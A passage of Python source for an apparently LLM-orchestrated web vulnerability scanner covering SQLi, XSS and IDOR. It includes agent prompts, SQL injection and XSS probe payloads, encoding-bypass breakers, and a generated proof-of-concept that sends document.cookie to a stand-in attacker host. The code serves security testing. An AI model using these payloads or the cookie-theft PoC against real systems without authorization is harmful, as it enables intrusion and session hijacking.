"""멀티에이전트 스캔 — 취약점별 전문가가 '결정론 탐지기(도구) + raw 적응 + conclude'.

**현재 CLI 기본(full_scan 은 llm_probe=True): SQLi/XSS 확정은 scaffold 가 한다 — 코드가
증거카드·정량수치·재확인 가드를 계산하고 LLM N=3 자기일관성 투표가 판정(quote-break 만 코드
선제확정). IDOR 만 atom(결정론 교차접근). 아래 '결정론 탐지기 먼저 → 양성=확정' 서술은 설계
기층이자 비기본 모드(use_detector 분기, llm_probe/scaffold_only OFF)다 — 기본에선 도달 안 함.**

재설계(사용자/포크 결정): 7b 는 약한 '판정자'가 아니라 강한 '오케스트레이터'다.
각 전문가는 고수준 결정론 탐지기(SQLiDetector/XSSDetector/IDORDetector)를 먼저 돌려
판정을 결정론에 위임한다(표준 배터리 — error/boolean/time, 브라우저 실행, 2계정 교차).
탐지기가 양성이면 그 Finding 으로 확정(7b 생략 — 비용↓). 음성이면 그때만 전문가(7b)가
raw 프리미티브(sql_probe/xss_probe/http_as)로 **비표준 컨텍스트('))·필터우회·특이 닫기)를
적응형으로 더 파서 longtail 을 메운다**. (결정론 바닥 + LLM 적응 확장)

음성 longtail 의 **판정**(기본 judge_mode=llm_scaffold): 코드는 정량 산수(타이밍 마진·
신규성·길이 안정성)만 '증거 카드'로 계산하고, 최종 판정은 LLM(N=3 자기일관성)이 한다
— "수치비교는 코드, 판단은 LLM"(3런 반복측정에서 atom 급 2안정TP·0FP, [[recall-over-0fp]]).
atom(순수 결정론 판정)은 선택형 기준점으로 남는다(--judge atom). raw 로 추가 발견한 것도
Finding 으로 보고한다. SPA 해시라우트 XSS 는 expert_tools._url_with_param 가 처리.

**scaffold_only(기본 True)**: SQLi/XSS 는 결정론 탐지기를 아예 스킵하고 scaffold(증거카드+
N=3)가 1차 판정한다 — "탐지기 없이 scaffold 만으로도 탐지기급"(주스숍 end-to-end 5건 0FP).
IDOR 판정만은 모드/플래그 무관 atom 고정(_judge_verdict): 수평-read verdict 가 완전 결정론
(status=200·anon공개·own동일 가드로 100% 닫힘)이라 LLM 이 재현만 하고 비용·분산만 추가하기
때문. --no-scaffold-only 로 탐지기-우선 복구.
"""

from __future__ import annotations

from collections import Counter
from typing import Any
import json
import re
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

import requests

from ..agent.loop import Agent
from ..agent.tools import ToolRegistry
from ..core.finding import Evidence, Finding
from ..detectors.base import target_from_input_point
from ..detectors.idor import IDORDetector
from ..detectors.sqli import SQLiDetector
from ..detectors.xss import XSSDetector
from ..llm.client import OllamaClient
from ..recon.auth import build_idor_target
from .expert_tools import (_url_with_param, _url_with_path_segment,
                           build_sqli_tools, build_xss_tools,
                           _sqli_request, _DB_ERRORS)

_CONCLUDE = (
    "\n조사를 마치면 **반드시 conclude(vulnerable, signal, reason)** 를 한 번 호출하라. "
    "vulnerable=true/false, signal=근거(db_error/boolean-diff/executed/cross-access 등), "
    "reason=어떤 관측에서 그렇게 판단했는지 한 줄."
)

# 음성(표준 배터리 miss) 이후, 전문가가 비표준 컨텍스트를 적응형으로 더 파도록 지시하는 프롬프트
_SQLI_DIG = (
    "너는 SQL Injection 전문가다. 표준 배터리(scan_sqli)는 이미 **음성**이 나왔다. "
    "네 임무는 표준이 놓치는 **비표준 컨텍스트**를 sql_probe(value)로 적응형으로 더 파는 것이다:\n"
    "- 특이한 닫기: 1') / 1'))  / 1\")  / 1`) 등 괄호·따옴표 조합\n"
    "- 주석 스타일: -- , #, /**/ , ;--\n"
    "- 필터우회: 공백→/**/, 대소문자 섞기, 이중 URL 인코딩\n"
    "기준값(1)과 변형을 보내 **db_error 가 새로** 나타나거나 참/거짓 **length 차이**가 나면 취약. "
    "길이가 같으면 불리언 근거 아님. 3~6회 시도." + _CONCLUDE
)

_XSS_DIG = (
    "너는 XSS 전문가다. 표준 탐지(scan_xss)는 이미 **음성**이다. xss_probe(prefix)로 "
    "표준이 놓친 **컨텍스트 탈출 접두**를 적응형으로 더 시도하라(예: \"'>, </title>, </script>, "
    "</textarea>, \"'><svg onload=1>, 특이 속성 컨텍스트). **executed=true 여야 취약**(signal=executed). "
    "dom_parsed 만이면 취약 아님. 4~6회 prefix 를 바꿔 실행을 유도." + _CONCLUDE
)

_IDOR_DIG = (
    "너는 IDOR 전문가다. 표준 교차접근 검사(check_idor)는 이미 **음성**이다. http_as(account)로 "
    "'attacker'/'victim' 응답을 다시 비교해 표준이 놓친 접근통제 결함을 찾아라(상태코드·길이·본문). "
    "공격자 계정으로 피해자 객체가 200+피해자데이터면 취약(cross-access). 2~4회 비교." + _CONCLUDE
)


# ── 날것(no-detector) 모드: 탐지기 없이 7b 가 raw 관측으로 직접 판정 (A/B 비교용) ──
# 사용자 가설 "완결성 + 강한 지침이면 탐지기 없이도 되나?" 검증. 강한 명시 규칙 + 시드 제공.
_SEED_PROBES: dict[str, list] = {
    "sqli": [("sql_probe", {"value": v}) for v in (
        "1", "1",                                   # baseline ×2 (안정성 가드용)
        "1'", "1\"",                                 # 오류기반/컨텍스트 깨짐(홑·겹따옴표)
        "1 AND 1=1", "1 AND 1=2",                    # 불리언(참/거짓)
        "1' AND '1'='1", "1' AND '1'='2",            # 문자열 컨텍스트 불리언
        "1'))-- -",                                  # 비표준 닫기
        "1 AND SLEEP(2)", "1 AND SLEEP(0)",          # 시간기반(MySQL 숫자) + 대조군
        "1' AND SLEEP(2)-- -", "1' AND SLEEP(0)-- -",  # 시간기반(MySQL 문자열) + 대조군
        # 파생 테이블형(동결 canonical): 'AND SLEEP' 은 WHERE 앞 조건이 거짓(기준값에 맞는 행 없음)이면
        # 평가되지 않는다(bWAPP sqli_15: 'test' AND SLEEP(3) = 0.007s). 파생 테이블은 WHERE 전에
        # 먼저 실체화돼 행과 무관하게 1회 실행된다(같은 조건 3.0s, 2026-12-20 재현).
        "1' AND (SELECT 1 FROM (SELECT SLEEP(2))x)-- -", "1' AND (SELECT 1 FROM (SELECT SLEEP(0))x)-- -",
        "1 AND pg_sleep(2)", "1' AND pg_sleep(2)-- -")],  # 시간기반(Postgres)
    # 컨텍스트 다양성(접두)만 변주 — 실행 벡터 다양성(img/svg/input/script)은 페이로드가 자동.
    # 마지막은 '만능 종료' 접두: 특수 요소 컨텍스트(title/textarea/script/option/…)를 모두 닫고 탈출.
    "xss": [("xss_probe", {"prefix": p}) for p in (
        "", "\"'>",
        "</title></textarea></script></option></noscript></style>\"'>")],
    "idor": [("http_as", {"account": a}) for a in ("attacker", "victim", "anon", "owner")],
}

# SQLi '평범한 기준값' 판별 — 따옴표·괄호·= ·sleep 없으면 평범(baseline/안정성 가드용)
_SQLI_SPECIAL = re.compile(r"['\"()=]|sleep", re.I)

# 문자열-리터럴 컨텍스트 발견용 브레이커: (이름, 비균형 깨짐 접미, 균형 복구 접미, raw_encoded).
# 비균형 접미가 쿼리를 깨 기준과 크게 달라지고(길이 급변 또는 신규 db_error), 균형 접미(이스케이프)
# 로 기준이 복구되면 그 컨텍스트로 주입이 문법에 닿은 것으로 확정한다(0-FP — 복구 대칭이 입력거부/
# WAF 와 구분; 단순 거부는 균형 접미로도 기준 복귀 안 함). 홑따옴표 하나만 보던 quote-break 를
# 겹따옴표 + **인코딩 채널**(와이드바이트·이중인코딩)까지 일반화 — sqlmap 류 '컨텍스트/채널 지문'의
# 최소 결정론 버전. 복구 대칭 가드는 전송 채널과 무관해 인코딩-우회에도 같은 0-FP 보장.
#   · raw_encoded=True 접미는 **이미 와이어 인코딩된 문자열**(quote() 우회 전송): 와이드바이트
#     %BF%27 은 addslashes('→\')+GBK 에서 0xBF5C 가 한 글자로 \ 를 먹어 ' 1개만 남아 깨짐,
#     %BF%27%BF%27 은 ' 2개=균형 복구. 이중인코딩 %2527 은 디코드-2회 앱에서만 '로 디코드돼 깨짐.
#   · 복구=깨짐×2(균형 중복)로 전 채널 동일 패턴. 괄호/식별자/숫자무따옴표는 미포함(전자=복구 균형
#     보장난해 보류, 후자=boolean-diff·time-delay 담당).
_CTX_BREAKERS: list[tuple[str, str, str, bool]] = [
    ("홑따옴표",     "'",             "''",            False),  # WHERE x='$' · LIKE '%$%'
    ("겹따옴표",     '"',             '""',            False),  # WHERE x="$"
    ("와이드바이트", "%BF%27",        "%BF%27%BF%27",  True),   # GBK addslashes 우회(0xBF 0x27)
    ("이중인코딩",   "%2527",         "%2527%2527",    True),   # 디코드-2회 필터 우회
]

_SQLI_RAW = (
    "너는 SQL Injection 전문가다. sql_probe(value) 관측으로 **직접 판정**한다. 시드 관측이 이미 제공됨.\n"
    "**판정 규칙(엄격히):**\n"
    "1) 오류기반(가장 확실): 기준값(1)은 db_error=None 인데 변형값(1' 등)에서 **db_error 가 non-null** → "
    "즉시 conclude(true, db_error). 추가 확인 불필요.\n"
    "2) 불리언: `1 AND 1=1`(참) vs `1 AND 1=2`(거짓)의 **length 가 서로 다를 때만** 취약(boolean-diff). "
    "**length 가 같으면 취약 아님 — 절대 취약이라 하지 마라.**\n"
    "3) 시간: elapsed_ms 한 번 높은 건 스파이크다. 무시. (SLEEP 2회 재현+대조군 아니면 금지)\n"
    "4) 위 신호 없으면 conclude(false). 관측값만, 추측 금지.\n"
    "표준이 막히면 비표준 닫기(1')·1'))·필터우회(/**/)를 sql_probe 로 더 시도." + _CONCLUDE
)

_XSS_RAW = (
    "너는 XSS 전문가다. xss_probe(prefix) 관측으로 직접 판정한다. 시드 관측 제공됨.\n"
    "**판정 규칙(엄격히): executed=true 인 prefix 가 하나라도 있어야 취약**(signal=executed, 즉시 conclude). "
    "reflected·dom_parsed 만 true 이고 executed 가 전부 false 면 **취약 아님**(실행 안 됨). "
    "다양한 prefix(\"'>, </title>, </script>, </textarea>, svg onload)로 실행을 유도." + _CONCLUDE
)

_IDOR_RAW = (
    "너는 IDOR 전문가다. http_as(account) 로 attacker/victim 응답을 비교해 직접 판정한다. 시드 제공됨.\n"
    "**판정 규칙: attacker 요청이 status=200 이고 length 가 victim 과 비슷(차≤60)하면** 취약"
    "(cross-access, 공격자가 피해자 객체 획득). attacker 가 401/403/404 거나 length 가 많이 다르면 아님." + _CONCLUDE
)

# LLM-probe 모드 프롬프트 — 고정 배터리(_SEED_PROBES) 없이 LLM 이 **프로브를 스스로 생성**해 조사.
# 판정은 코드(_judge_verdict 백스톱: db_error 신규성·불리언 길이·시간 재확인 + N=3 투표)가 하므로,
# 프롬프트는 '판정'이 아니라 '포괄적 프로빙'을 지시한다. 코드가 보는 구조(깨끗한 기준 + 변형)가 sink 에
# 꼭 담기도록 전략을 강하게 안내하되 값은 LLM 이 고르고 막히면 비표준으로 적응(배터리의 완결성을
# LLM 주도로 재현+확장). "시간 무제한" 전제라 스텝·시간상한 넉넉(_LLM_PROBE_STEPS/_LLM_PROBE_TIME_S).
_SQLI_EXPLORE = (
    "너는 SQL Injection 전문가다. sql_probe(value) 로 **값을 스스로 골라** 주입면을 조사한다.\n"
    "판정은 코드가 관측(길이·db_error·시간)으로 결정한다 — 너의 임무는 신호가 드러나도록 **빠짐없이 프로빙**.\n"
    "반드시 이 구조를 sink 에 남겨라(코드가 기준 대비 '차등'을 본다):\n"
    "· 깨끗한 기준값 '1' 을 먼저 1회 이상(신규성·불리언 비교의 기준점 — 이게 없으면 코드가 확정 못 함).\n"
    "· 오류유발: 1' , 1\" , 1') , 1'))-- -  (DB 구문오류를 끌어낸다).\n"
    "· 불리언 쌍: 1 AND 1=1(참) 과 1 AND 1=2(거짓); 문자열컨텍스트 1' AND '1'='1 / 1' AND '1'='2.\n"
    "· 시간: 1 AND SLEEP(2) 와 대조군 1 AND SLEEP(0); 문자열 1' AND SLEEP(2)-- -.\n"
    "막히면 적응하라: 주석(-- , #, /**/), 괄호 수를 바꾼 닫기(1')) 등), UNION, 인코딩.\n"
    "충분히 조사했으면 conclude 로 마쳐라. **추측 금지 — 관측만.**" + _CONCLUDE
)
_XSS_EXPLORE = (
    "너는 XSS 전문가다. xss_probe(prefix) 로 **접두를 스스로 골라** 실행 가능 여부를 조사한다.\n"
    "판정은 코드가 관측(executed 마커)으로 결정한다 — 너의 임무는 실행을 끌어낼 **접두를 빠짐없이 시도**.\n"
    "컨텍스트 탈출을 폭넓게: 빈 접두(기준), \"'> , 태그닫기(</title></textarea></script></option></noscript></style>),\n"
    "속성/스크립트/이벤트 컨텍스트별 닫기. executed=true 가 한 번이라도 나오게 유도하라.\n"
    "막히면 다른 닫기·인코딩으로 적응. 충분히 시도했으면 conclude 로 마쳐라." + _CONCLUDE
)
_IDOR_EXPLORE = (
    "너는 IDOR 전문가다. http_as(account) 로 **계정별 응답을 스스로 관측·비교**해 접근통제를 조사한다.\n"
    "판정은 코드가 교차접근 가드로 결정한다 — 너의 임무는 **네 계정을 반드시 모두 관측**해 코드가\n"
    "비교·배제할 증거를 남기는 것(가드 계정이 하나라도 빠지면 코드가 확정하지 않는다):\n"
    "· http_as('victim')   — 피해자 자기객체(비교 기준)\n"
    "· http_as('attacker') — 공격자가 피해자객체 접근 시도(핵심)\n"
    "· http_as('anon')     — 미인증 접근(공개면 IDOR 아님 — 배제 증거, 필수)\n"
    "· http_as('owner')    — 공격자 자기객체(객체별 응답인지 — 배제 증거, 필수)\n"
    "넷 다 호출한 뒤 conclude 로 마쳐라. 추측 금지 — 코드가 관측으로 판정한다." + _CONCLUDE
)
_EXPLORE_PROMPT = {"sqli": _SQLI_EXPLORE, "xss": _XSS_EXPLORE, "idor": _IDOR_EXPLORE}

# A-아블레이션: 단일 제너럴리스트 프롬프트 — 한 에이전트가 같은 입력 지점에서 SQLi·XSS 를 모두
# 조사한다(역할분담 전문가 2개를 1개로 합침). 두 전문가 프롬프트의 프로빙 지침을 병합하되, 판정은
# 전문가 경로와 동일하게 코드 오라클이 한다. 멀티에이전트 역할분담의 이점 분리 측정용.
_GENERALIST_EXPLORE = (
    "너는 웹 취약점 전문가다. 하나의 입력 지점에 대해 **SQL Injection 과 XSS 를 모두** 조사한다. "
    "sql_probe(value) 와 xss_probe(prefix) 로 값/접두를 스스로 골라 프로빙한다. 판정은 코드가 관측으로 결정한다.\n"
    "[SQLi — sql_probe] 깨끗한 기준값 '1' 을 먼저(기준점) → 오류유발(1' , 1\" , 1') , 1'))-- -) → "
    "불리언 쌍(1 AND 1=1 참 / 1 AND 1=2 거짓; 문자열 1' AND '1'='1 / 1' AND '1'='2) → "
    "시간(1 AND SLEEP(2) vs 대조군 SLEEP(0); 문자열 1' AND SLEEP(2)-- -). 막히면 주석·괄호·UNION·인코딩으로 적응.\n"
    "[XSS — xss_probe] 빈 접두(기준) → \"'> → 태그닫기(</title></textarea></script></option></noscript></style>) → "
    "속성/스크립트/이벤트 컨텍스트별 닫기. executed=true 가 한 번이라도 나오게 유도. 막히면 다른 닫기·인코딩으로 적응.\n"
    "**두 취약점 모두 빠짐없이 프로빙**한 뒤 conclude 로 마쳐라. 추측 금지 — 관측만." + _CONCLUDE
)


def _seed_summary(sink: list) -> str:
    lines = []
    for o in sink[:10]:
        if "value" in o:
            lines.append(f"  value={o.get('value')!r} → status={o.get('status')}, "
                         f"len={o.get('length')}, db_error={o.get('db_error')}")
        elif "prefix" in o:
            lines.append(f"  prefix={o.get('prefix')!r} → reflected={o.get('reflected')}, "
                         f"dom_parsed={o.get('dom_parsed')}, executed={o.get('executed')}")
        elif "account" in o:
            lines.append(f"  {o.get('account')} → status={o.get('status')}, len={o.get('length')}")
    return "\n".join(lines)


def _abs(base: str, path: str) -> str:
    p = urlsplit(base)
    netloc = (p.hostname or "") + (f":{p.port}" if p.port else "")
    return urlunsplit((p.scheme, netloc, path if path.startswith("/") else "/" + path, "", ""))


def _is_noise(ip: Any) -> bool:
    loc = (getattr(ip, "location", "") or "").lower()
    return "socket.io" in loc or getattr(ip, "kind", "") == "websocket"


def _priority(ip: Any, t: Any) -> int:
    """구조적 우선순위(낮을수록 먼저). 완결성(모든 엔드포인트 탐지) 덕에 '드롭'이 아니라
    7b dig 순서만 정함 → 앱별 overfit 무해. 키워드(search/login 등) 대신 구조 신호만:
    집중 힌트 유무 · 본문/쓰기 주입면."""
    hint = getattr(ip, "vuln_hint", []) or []
    s = 0
    if bool(hint) and set(hint) != {"idor", "sqli", "xss"}:   # 집중(단일) 힌트 = 고신호
        s -= 2
    if t.kind in ("json_body", "form_body", "form"):           # 본문/쓰기 주입면
        s -= 1
    return s


# WVA_ORCH_PRIOR=probe 전용 — 무-LLM 사전프로브. 엔드포인트당 기준/변형 2회 요청으로 신호를
# 한 번만 관측(_probe_observe)하고, 그 관측을 취약점별로 다르게 채점(_probe_score_for)한다.
# SQLi 순서는 DB오류·상태·길이 신호로, XSS 순서는 (미이스케이프) 반사 신호로 — 신호 혼선 제거.
# 판정이 아니라 **예산 배분 순서**만 바꾼다(판정·0-FP 불변). 오케스트레이터 경로엔 결정론 drain 이
# 없어 순서가 recall@budget 에 직접 영향 → 그래서 순서를 신호로 배분한다.
# 마커에 프로세스별 난수 접미(_PROBE_SALT)를 붙여 저장형 페이지에 남은 이전 런 잔재가 반사 판정을
# 오염시키지 않게 한다(런 간 재현성). 기준값은 특수문자 없음, 변형값만 꺾쇠/따옴표 포함.
import os as _os_probe
_PROBE_SALT = _os_probe.urandom(3).hex()         # 런(프로세스)별 고유 — 저장형 잔재와 충돌 방지

# ── LLM 판정·투표 재현성(사용자 지시 2026-12-20): temperature·seed 고정 ──────────────
# 판정/투표/구조추론/적대검증 등 **모든 LLM 판정 호출**에 고정 temperature·seed 를 준다.
# 투표(N=3 자기일관성)는 서로 다른 고정 seed(seed_offset=0,1,2)로 다양성을 재현 가능하게 유지한다
# (temperature>0 + distinct seed = reproducible diversity; temp=0 이면 N 표가 동일해져 투표 무의미).
# 런 seed 는 env(WVA_LLM_SEED)로 받는다. Ollama=seed 반영, Anthropic=seed 미지원→temperature 만 적용.
# XSS 실행 오라클(window 마커 게이트)엔 적용 안 함 — 그건 LLM 이 아니라 결정론 관측이다.
_LLM_TEMP = float(_os_probe.environ.get("WVA_LLM_TEMP", "0.7"))
_LLM_SEED = int(_os_probe.environ.get("WVA_LLM_SEED", "0"))


def _mk_llm(model: str, seed_offset: int = 0, num_ctx: "int | None" = None):
    """판정/투표/구조추론용 LLM 클라이언트 — temperature·seed 고정(재현성).

    seed_offset: 투표 i 번째에 서로 다른 고정 seed 를 주기 위한 오프셋(0,1,2…).
    """
    return OllamaClient(model=model, temperature=_LLM_TEMP,
                        seed=_LLM_SEED * 1000 + seed_offset, num_ctx=num_ctx)
_PROBE_MARK = f"wvaprb{_PROBE_SALT}"             # 소문자(대소문자 무시 비교)
_PROBE_BASE = _PROBE_MARK                         # 중립 기준값(특수문자 없음)
_PROBE_MUT = f"{_PROBE_MARK}'\"<x{_PROBE_SALT}>"  # 변형값: SQL 특수문자 + HTML 꺾쇠(미이스케이프 반사 관측)


def _probe_send(t: Any, value: str, cookies: dict | None):
    """채널(kind)에 맞게 값을 한 번 보내 (status, body) 관측. 가벼운 단발 요청."""
    kind = getattr(t, "kind", "query") or "query"
    try:
        if kind == "header":
            name = getattr(t, "param", "") or "User-Agent"
            r = requests.get(t.url, headers={name: value}, cookies=cookies or None, timeout=10)
        elif kind == "cookie":
            name = getattr(t, "param", "") or "x"
            ck = dict(cookies or {}); ck[name] = value
            r = requests.get(t.url, cookies=ck, timeout=10)
        elif kind == "path_self":
            r = requests.get(_url_with_path_segment(t.url, value), cookies=cookies or None,
                             timeout=10)
        else:                                   # query/form_body/form/json_body
            r = _sqli_request(t, value, cookies)
        return r.status_code, (r.text or "")
    except Exception:  # noqa: BLE001
        return None, ""


def _probe_observe(t: Any, cookies: dict | None) -> dict:
    """엔드포인트 1회 관측(기준/변형 2요청) → 취약점-중립 신호 dict. 엔드포인트당 한 번만 호출."""
    b_status, b_body = _probe_send(t, _PROBE_BASE, cookies)
    if b_status is None:
        return {}
    m_status, m_body = _probe_send(t, _PROBE_MUT, cookies)
    if m_status is None:
        return {}
    low, b_low = m_body.lower(), b_body.lower()
    bracket = f"<x{_PROBE_SALT}>"                 # 미이스케이프면 그대로, 인코딩되면 &lt; 로 깨짐
    return {
        "db_error_new": (any(s in low for s in _DB_ERRORS)
                         and not any(s in b_low for s in _DB_ERRORS)),
        "status_changed": (m_status != b_status),
        "len_delta": (abs(len(m_body) - len(b_body)) / max(len(b_body), 1)) if b_body else 0.0,
        "reflected": (_PROBE_MARK in low),        # 마커가 응답에 등장(반사 자체)
        "reflected_raw": (bracket in low),        # 꺾쇠가 미이스케이프로 반사(실 XSS 싱크 신호)
    }


def _probe_score_for(vuln: str, obs: dict) -> float:
    """취약점별 채점 — 신호를 그 클래스에 맞게만 가중(SQLi↔오류/상태/길이, XSS↔미이스케이프 반사)."""
    if not obs:
        return 0.0
    if vuln == "sqli":
        s = 0.0
        if obs.get("db_error_new"):
            s += 4.0
        if obs.get("status_changed"):
            s += 2.0
        if obs.get("len_delta", 0.0) > 0.05:
            s += 1.0
        return s
    if vuln == "xss":
        s = 0.0
        if obs.get("reflected_raw"):
            s += 4.0                              # 미이스케이프 꺾쇠 반사 = 강신호
        elif obs.get("reflected"):
            s += 1.0                              # 반사는 되나 이스케이프됨 = 약신호
        return s
    return 0.0


# 반사형 XSS 싱크가 될 수 있는 '텍스트형' 입력 타입(값 자유 + HTML 로 되비칠 소지).
# select/checkbox/radio/hidden/file/number/date 등 상태·컨트롤 타입은 제외(예산 절감, 비과적합:
# 필드명 아닌 타입 기준). 타입 미상("")은 text 기본값으로 간주.
_FORM_XSS_TEXT_TYPES = frozenset({"", "text", "search", "textarea", "url", "email", "tel"})


def _form_xss_dispatch_ok(ip: Any, t: Any) -> bool:
    """브라우저 제출(form) 반사 XSS 디스패치 대상인지 — POST 폼의 '텍스트형 보이는' 필드만.

    GET 폼 필드는 같은 이름의 query 입력점이 URL 주입으로 XSS 를 이미 담당(중복 회피) → POST 만.
    POST 폼은 쿼리 주입으로 핸들러에 못 닿아(폼기반 반사 XSS 통째 사각) 브라우저 제출/본문 POST 가
    유일한 경로. select/hidden 등 컨트롤 타입은 반사 싱크가 아니라 예산 낭비라 텍스트형만 통과.
    실제 확정은 실행 오라클(window 마커)이 게이트하므로 느슨해도 0-FP 유지."""
    return (getattr(t, "kind", "") == "form"
            and (getattr(t, "method", "GET") or "GET").upper() == "POST"
            and (getattr(ip, "input_type", "") or "").lower() in _FORM_XSS_TEXT_TYPES)


def _dedup_by_endpoint(items: list, route_param: str | None = None) -> list:
    """엔드포인트(경로)당 가장 유망한 대상 하나만 — 단, **주입 채널(kind)이 다르면 별개로 유지**.

    query(GET 쿼리)·json_body(JSON 본문)·form_body(urlencoded 본문)·header·cookie·path_self 는
    서버에 가 닿는 경로가 달라 같은 (path,param)이라도 서로를 대체하지 못한다 → 채널별 각각 검사.
    GET 쿼리 채널(query·api_param)만 기본으로 병합하고 나머지는 `#kind` 로 분리한다. 안 그러면
    예: DVWA `/vulnerabilities/sqli/?id` 는 GET 쿼리 SQLi 인데, 표면자문이 같은 id 를 json_body 로
    과대제안 → 한 엔드포인트로 병합돼 SQLi 전문가가 JSON 본문만 쏘고 진짜 GET 쿼리 SQLi 를 통째로
    놓친다(실측 FN). 예산은 여전히 distinct (엔드포인트×채널) — 드롭이 아니라 분리."""
    best: dict = {}
    for pr, ip, t in items:
        ep = _endpoint_key(t.url, route_param)       # 라우팅-인식 키(쿼리라우팅 앱 붕괴 방지)
        kind = getattr(t, "kind", "") or "query"
        if kind not in ("query", "api_param"):       # GET 쿼리 외 채널은 분리(둘 다 검사)
            ep += f"#{kind}"
            if kind in ("header", "cookie"):         # 같은 페이지의 서로 다른 헤더/쿠키 이름은
                ep += f":{getattr(t, 'param', '')}"   # **서로 다른 반사 채널** → param 까지 키에 포함
        if ep not in best or pr < best[ep][0]:
            best[ep] = (pr, ip, t)
    return sorted(best.values(), key=lambda x: x[0])


def _idor_raw_tools(victim_url: str, attacker: Any, victim: Any,
                    owner_url: str | None = None) -> ToolRegistry:
    """IDOR raw 적응 도구 — account 만 고르면 해당 객체를 GET(JWT 복사 불필요).

    attacker/victim/anon 은 '피해자 객체'를, owner 는 '공격자 자기 객체'(own_differs 가드용)를 요청.
    """
    reg = ToolRegistry()

    @reg.register(
        name="http_as",
        description=(f"객체를 지정 계정으로 GET 해 status/length/body_excerpt 관측. account="
                     "'attacker'/'victim'/'anon'(미인증)은 피해자객체, 'owner'는 공격자 자기객체."),
        parameters={"type": "object", "properties": {
            "account": {"type": "string", "enum": ["attacker", "victim", "anon", "owner"]}},
            "required": ["account"]},
    )
    def http_as(account: str) -> dict[str, Any]:
        url, hdr = victim_url, {}
        if account == "attacker":
            hdr = getattr(attacker, "headers", {}) or {}
        elif account == "victim":
            hdr = getattr(victim, "headers", {}) or {}
        elif account == "owner":                     # 공격자 자기 객체(own_differs 가드용)
            url, hdr = (owner_url or victim_url), getattr(attacker, "headers", {}) or {}
        # anon: 미인증(헤더 없음) — 공개데이터 가드용
        try:
            r = requests.get(url, headers=hdr, timeout=10)
        except Exception as exc:  # noqa: BLE001
            return {"error": str(exc)[:140]}
        return {"account": account, "status": r.status_code, "length": len(r.text),
                "body_excerpt": r.text[:160].replace("\n", " ")}

    return reg


# atom(결정론 코드 판정)이 확정한 신호는 '관측된 사실'이므로, 결정론 탐지기와 동일한
# 신호명·신뢰도로 정규화한다 → triage 의 SIGNAL_BONUS·severity 가 탐지기 발견과 같은 등급이
# 되도록(예: window 마커 HIT 실행형 XSS = reflected-executed 0.95 → high, 신규 db_error =
# error-based 0.9 → high). 사용자 설계: "탐지기 양성은 결정론 유지, 음성 longtail 만 scaffold /
# 수치 비교는 코드". atom 음성 longtail(LLM scaffold/raw 판정)은 그대로 낮은 신뢰도.
_ATOM_SIGNAL_GRADE: dict[tuple[str, str], tuple[str, float]] = {
    ("xss", "executed"):      ("reflected-executed", 0.95),
    ("sqli", "db_error"):     ("error-based", 0.9),
    ("sqli", "quote-break"):  ("error-based", 0.9),
    ("sqli", "boolean-diff"): ("boolean-based", 0.8),
    ("sqli", "time-delay"):   ("time-based", 0.85),
    ("idor", "cross-access"): ("horizontal-idor", 0.9),
    ("idor", "vertical-idor"): ("vertical-idor", 0.9),
    ("idor", "vertical-write-idor"): ("vertical-write-idor", 0.9),
    ("idor", "unauth-write"): ("unauth-write", 0.9),
}


def _target_method(t: Any) -> str:
    """주입 대상의 실제 HTTP 메서드(대문자). t.method 가 있으면 그대로, 없으면 폼 계열
    (form/form_body)은 POST, 나머지는 GET. 리포트 기록용 — 프로브 동작과 무관."""
    m = (getattr(t, "method", "") or "").strip().upper()
    if m:
        return m
    return "POST" if getattr(t, "kind", "") in ("form", "form_body") else "GET"


def _llm_finding(vuln: str, url: str, method: str, param: str, verdict: dict,
                 kind: str = "") -> Finding:
    """판정 결과 → Finding. atom(결정론 코드 확정) 신호는 결정론 탐지기급 신호명·신뢰도로,
    그 외(scaffold/raw longtail = LLM 판정)는 낮은 신뢰도로 기록한다."""
    sig_in = verdict.get("signal") or ""
    src = verdict.get("source") or ""
    graded = _ATOM_SIGNAL_GRADE.get((vuln, sig_in)) if src == "atom" else None
    if graded:
        signal, confidence = graded
        judged = "atom(결정론 코드 확정·탐지기급)"
    else:
        signal = sig_in or f"llm-{vuln}"
        confidence = 0.7 if src == "atom" else 0.5
        judged = "expert-raw-longtail(atom확증)"
    location = {"url": url, "method": method, "param": param}
    if kind:
        location["kind"] = kind
    return Finding(
        vuln_type=vuln,
        location=location,
        signal=signal,
        confidence=confidence,
        evidence=Evidence(
            request=f"{method} {url} [{param}]",
            response_excerpt=(verdict.get("reason") or "")[:300],
            detail={"llm_verdict": verdict, "judged_by": judged},
        ),
        repro_steps=[verdict.get("reason") or f"{vuln} {signal} 판정"],
    )


def _xss_complete_poc(target: Any, win_prefix: str | None) -> dict:
    """멀티에이전트 XSS executed finding 용 완성형 PoC(브라우저 실행). 탐지기(xss.py)와 동형:
    browser_url(실제 페이로드 든 URL) + weaponized(쿠키 탈취 예시) + 주석. XSS 는 curl 이 아니라
    '브라우저로 열어야' 실행되므로 complete_poc(type=xss)로 report/html_report 가 전용 렌더한다.
    win_prefix: executed=true 를 낸 컨텍스트 탈출 접두(없으면 표준 "'> 로 폴백)."""
    prefix = win_prefix if win_prefix is not None else "\"'>"
    kind = (getattr(target, "kind", "") or "query")
    param = getattr(target, "param", "") or ""
    url = getattr(target, "url", "") or ""
    demo = prefix + "<img src=x onerror=alert(document.domain)>"          # 가시적 실행(브라우저 alert)
    weaponized = (prefix + "<img src=x onerror=\"new Image().src="
                  "'//ATTACKER.example/c?'+encodeURIComponent(document.cookie)\">")  # 쿠키 탈취 예시
    cp: dict = {"type": "xss", "weaponized": weaponized}
    if kind in ("query", "") and param:
        cp["browser_url"] = _url_with_param(url, param, demo)
        cp["note"] = ("브라우저에서 아래 URL 을 열면 주입 스크립트가 실행됨(실측: window 마커 HIT). "
                      "완성형 공격은 아래 예시처럼 세션 쿠키를 공격자 서버로 전송한다. "
                      "(XSS 는 curl 로 실행되지 않으므로 브라우저로 연다.)")
    elif kind == "path_self":
        cp["browser_url"] = _url_with_path_segment(url, demo)
        cp["note"] = ("브라우저에서 아래 URL(경로 주입) 을 열면 실행됨(실측). "
                      "완성형은 아래 예시처럼 쿠키를 탈취한다.")
    else:
        # 헤더·쿠키·폼(POST) 채널: 클릭 가능한 URL 로는 재현 불가 → 채널·페이로드 명시.
        cp["browser_url"] = url
        ch = {"header": "요청 헤더", "cookie": "쿠키 값", "form": "POST 폼 필드",
              "form_body": "POST 본문"}.get(kind, f"'{kind}' 채널")
        cp["note"] = (f"{ch} '{param}' 에 아래 페이로드를 실어 {url} 를 로드하면 실행됨(실측). "
